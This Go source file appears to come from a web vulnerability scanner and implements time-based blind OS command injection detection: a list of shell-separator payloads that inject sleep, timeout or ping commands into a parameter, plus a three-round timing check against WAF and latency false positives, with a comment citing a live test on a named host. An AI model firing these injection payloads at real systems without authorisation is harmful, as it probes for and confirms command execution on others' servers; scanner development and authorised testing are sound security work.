package cmdinjection

import (
	"context"
	"fmt"
	"time"
)

// sleepSeconds is how long each timing payload asks the shell to
// sleep. Long enough to clear ordinary network/processing jitter by a
// wide margin (see minTimingGap below), short enough not to tie up the
// target for long.
const sleepSeconds = 6

// timingPayloadTemplates mirror markerEchoPayloads' separator/
// substitution syntaxes, but invoke `sleep`/`timeout` instead of
// `echo` -- proof for an injection point that executes the command but
// never reflects its output anywhere. `%d` is replaced with
// sleepSeconds.
var timingPayloadTemplates = []string{
	"; sleep %d ;",
	"| sleep %d",
	"`sleep %d`",
	"$(sleep %d)",
	"&& sleep %d",
	"|| sleep %d",
	"\n sleep %d",
	"& timeout /t %d &",         // Windows cmd.exe
	"| timeout /t %d &",         // Windows cmd.exe, pipe variant
	"& ping -n %d 127.0.0.1 & ", // Windows fallback when timeout.exe is restricted
}

const minTimingGap = 4 * time.Second // see portscan.go in the ssrf package for why an absolute floor matters here, not just a ratio

// scalingRatioMin is the minimum ratio between the second confirmation
// attempt's delay-over-baseline and the first attempt's, required to
// treat the delay as a REAL injected sleep rather than a WAF/CDN's own
// reproducible throttle penalty on recognized attack-shaped payloads.
// The second attempt doubles the requested sleep duration (see
// secondSleepSecs below): a real `sleep N` scales linearly, so a
// perfect double would show ratio ~2.0, but realistic constant
// per-request overhead (TLS handshake, app processing time) dilutes
// that toward 1.0 as the overhead's share grows -- 1.4x is a
// deliberately conservative floor that still cleanly rejects a WAF's
// fixed penalty delay (which reproduces near-identically regardless of
// the requested duration, ratio ~1.0-1.1) while tolerating realistic
// overhead. This closes a real, previously unmitigated gap: a
// WAF/CDN that detects repeated shell-metacharacter payloads from the
// same source and imposes an artificial, reproducible throttle delay
// on matching requests -- not because a shell ever slept, but because
// the WAF itself is slow-walking recognized attack traffic -- would
// satisfy the OLD double-confirmation discipline (same fixed delay,
// reproduced twice) with zero real command execution. sqlmap's own
// time-based blind SQLi detection uses this identical
// vary-the-requested-duration-and-check-proportional-scaling technique
// for the same reason.
const scalingRatioMin = 1.4

// thirdConfirmMultiplier/thirdConfirmRatioMin add a THIRD, decisive
// confirmation round using a much larger requested sleep than the
// doubling round above, requiring a proportionally larger ratio too --
// found live (2026-09-09, partners.glia.com): a real finding that
// passed the doubling check (gap1=5.153s, gap2=7.246s, ratio=1.406 --
// barely over scalingRatioMin) turned out to be a false positive on
// direct manual reproduction, including injecting an actual `sleep 30`,
// which showed NO additional delay at all. Root cause: the target's OWN
// baseline latency was itself volatile (repeated direct requests to the
// same URL swung between ~1.1s and ~1.9s) -- a coincidentally-slow
// baseline sample plus two independently-slow "injected" samples can
// clear a 1.4x ratio purely by chance, with zero real sleep ever
// executing, which the doubling round alone cannot distinguish from a
// genuine reproducible scaling pattern. Requesting a much larger
// multiple (5x) and requiring a much larger ratio (2.5x, not just
// "still slow") makes a coincidental noise-driven pass this improbable
// -- the exact test that would have caught the live false positive
// immediately (the real sleep-30 request showed ratio ~0, nowhere near
// 2.5x).
const (
	thirdConfirmMultiplier = 5
	thirdConfirmRatioMin   = 2.5
)

// baselineVarianceFloor bounds how much two independent baseline
// samples of the SAME harmless value are allowed to differ before this
// target's own latency is judged too volatile to trust ANY timing
// signal against reliably -- the same live false positive above showed
// the target's baseline swinging by close to a second across ordinary,
// unrelated requests; testing further against a target already this
// noisy just invites the identical coincidental-pass failure mode
// again, so this bails out entirely (honest: no finding, not a guess)
// rather than proceeding on an unreliable foundation.
const baselineVarianceFloor = 2 * time.Second

// testTimingBlind establishes TWO same-parameter baselines (a harmless
// value, requested twice) first -- if they disagree by more than
// baselineVarianceFloor, this target's own latency is too volatile to
// trust a timing oracle against at all, and testing stops here rather
// than risking the exact coincidental-pass false positive documented
// above. Otherwise, tries each timingPayloadTemplates entry, flagging
// the first one whose response takes at least sleepSeconds-ish longer
// than the (higher of the two) baselines. A single slow payload could
// be ordinary target latency, so this requires the SAME payload
// TEMPLATE to reproduce a delay on a SECOND, independent request before
// reporting Exploited:true -- but the second attempt asks for DOUBLE
// the sleep duration, and the observed delay must scale up roughly
// proportionally (see scalingRatioMin), not just "still slow". Even
// then, a THIRD, decisive round (see thirdConfirmMultiplier/
// thirdConfirmRatioMin) requests a much larger sleep and requires a
// much larger ratio before this is ever reported -- a one-off network/
// GC fluke essentially never reproduces at all; a real injected sleep
// scales with the requested duration at every multiple; only a
// WAF/CDN's own fixed throttle penalty, or a target with volatile
// baseline latency, would pass the first two rounds without the third.
func testTimingBlind(ctx context.Context, paramName, pageURL string, get fetchFunc) *Finding {
	return timingBlindProbe(ctx, paramName, pageURL, get, sleepSeconds, minTimingGap, baselineVarianceFloor, timingPayloadTemplates)
}

// timingBlindProbe is the parameterized implementation behind
// testTimingBlind -- split out so tests can use a short sleep duration
// and small gap/variance floors instead of the real 6s/4s/2s defaults
// above. templates is the payload-template list to try (normally
// timingPayloadTemplates; wafbypass.go's obfuscated fallback passes its
// own IFS-obfuscated list through the SAME confirmation math below,
// unchanged -- see its own doc comment for why sharing this function
// matters: obfuscation only changes what's SENT, never what counts as
// confirmed).
func timingBlindProbe(ctx context.Context, paramName, pageURL string, get fetchFunc, sleepSecs int, gapFloor, varianceFloor time.Duration, templates []string) *Finding {
	_, baseElapsed1, _, err := get("test123")
	if err != nil {
		return nil
	}
	_, baseElapsed2, _, err := get("test456")
	if err != nil {
		return nil
	}
	if variance := absDuration(baseElapsed2 - baseElapsed1); variance >= varianceFloor {
		return nil // this target's own latency is too volatile to trust a timing oracle against reliably -- see baselineVarianceFloor's doc comment
	}
	baseElapsed := baseElapsed1
	if baseElapsed2 > baseElapsed {
		baseElapsed = baseElapsed2 // the higher of the two, so a lucky-fast baseline sample doesn't understate what "normal" looks like for this target
	}

	secondSleepSecs := sleepSecs * 2
	thirdSleepSecs := sleepSecs * thirdConfirmMultiplier

	for _, tmpl := range templates {
		if ctx.Err() != nil {
			return nil
		}
		payload1 := "test" + fmt.Sprintf(tmpl, sleepSecs)

		_, elapsed1, rawReq, err := get(payload1)
		if err != nil || !isDelayed(baseElapsed, elapsed1, gapFloor) {
			continue
		}

		payload2 := "test" + fmt.Sprintf(tmpl, secondSleepSecs)
		_, elapsed2, _, err := get(payload2)
		if err != nil || !isDelayed(baseElapsed, elapsed2, gapFloor) {
			continue // didn't reproduce at all -- treat the first as a one-off fluke, not confirmed
		}

		gap1 := elapsed1 - baseElapsed
		gap2 := elapsed2 - baseElapsed
		if !scalesProportionally(gap1, gap2, scalingRatioMin) {
			continue // reproduced, but didn't scale with the requested duration -- looks like a WAF/CDN's own fixed throttle delay on recognized attack payloads, not a real sleep
		}

		payload3 := "test" + fmt.Sprintf(tmpl, thirdSleepSecs)
		_, elapsed3, _, err := get(payload3)
		if err != nil || !isDelayed(baseElapsed, elapsed3, gapFloor) {
			continue // the decisive round didn't even clear the basic floor -- the doubling pass was almost certainly coincidental noise
		}
		gap3 := elapsed3 - baseElapsed
		if !scalesProportionally(gap1, gap3, thirdConfirmRatioMin) {
			continue // doubling looked plausible, but a much larger requested sleep didn't scale proportionally either -- exactly the live false-positive pattern this round exists to catch
		}

		return &Finding{
			Title:    "Blind OS command injection confirmed in parameter " + paramName + " (time-based)",
			Severity: SeverityCritical, Exploited: true,
			Description: fmt.Sprintf("Setting parameter %q to a value injecting a %ds sleep command made the response "+
				"take ~%s longer than a same-parameter baseline (%s), doubling the requested sleep to %ds made the "+
				"delay scale up proportionally to ~%s over baseline, and a third, much larger request (%ds) scaled up "+
				"proportionally again to ~%s over baseline -- ruling out one-off network/GC jitter (which wouldn't "+
				"reproduce at all), a WAF/CDN's own fixed throttle delay on recognized attack payloads (which would "+
				"reproduce identically regardless of the requested duration, not scale with it), AND a target whose "+
				"own baseline latency is simply volatile (which a coincidental doubling-round pass alone can't rule "+
				"out, but a much larger third confirmation practically can). The server executes shell commands built "+
				"from this parameter, but never reflects their output anywhere (that's why the marker-echo technique "+
				"didn't catch this one) -- a real, blind command injection.",
				paramName, sleepSecs, gap1.Round(time.Millisecond), baseElapsed.Round(time.Millisecond), secondSleepSecs,
				gap2.Round(time.Millisecond), thirdSleepSecs, gap3.Round(time.Millisecond)),
			Evidence: fmt.Sprintf("baseline=%s (variance between two samples: %s), injected(sleep %d)=%s (+%s over baseline), "+
				"injected(sleep %d)=%s (+%s over baseline), injected(sleep %d)=%s (+%s over baseline)",
				baseElapsed.Round(time.Millisecond), absDuration(baseElapsed2-baseElapsed1).Round(time.Millisecond),
				sleepSecs, elapsed1.Round(time.Millisecond), gap1.Round(time.Millisecond),
				secondSleepSecs, elapsed2.Round(time.Millisecond), gap2.Round(time.Millisecond),
				thirdSleepSecs, elapsed3.Round(time.Millisecond), gap3.Round(time.Millisecond)),
			URL: pageURL, RawRequest: rawReq,
		}
	}
	return nil
}

// scalesProportionally reports whether gap2 (the delay-over-baseline
// observed at a larger requested duration) grew by at least ratioMin
// relative to gap1 -- see scalingRatioMin/thirdConfirmRatioMin's doc
// comments for the specific thresholds and what each rules out.
func scalesProportionally(gap1, gap2 time.Duration, ratioMin float64) bool {
	if gap1 <= 0 {
		return false
	}
	ratio := float64(gap2) / float64(gap1)
	return ratio >= ratioMin
}

func absDuration(d time.Duration) time.Duration {
	if d < 0 {
		return -d
	}
	return d
}

// isDelayed reports whether candidate is meaningfully slower than
// baseline: an absolute floor, not just a ratio, so a target that's
// just generally a bit slow right now doesn't false-positive (see
// ssrf's portscan.go for the live-caught flake this exact pattern fixed).
func isDelayed(baseline, candidate time.Duration, gapFloor time.Duration) bool {
	gap := candidate - baseline
	return gap >= gapFloor
}
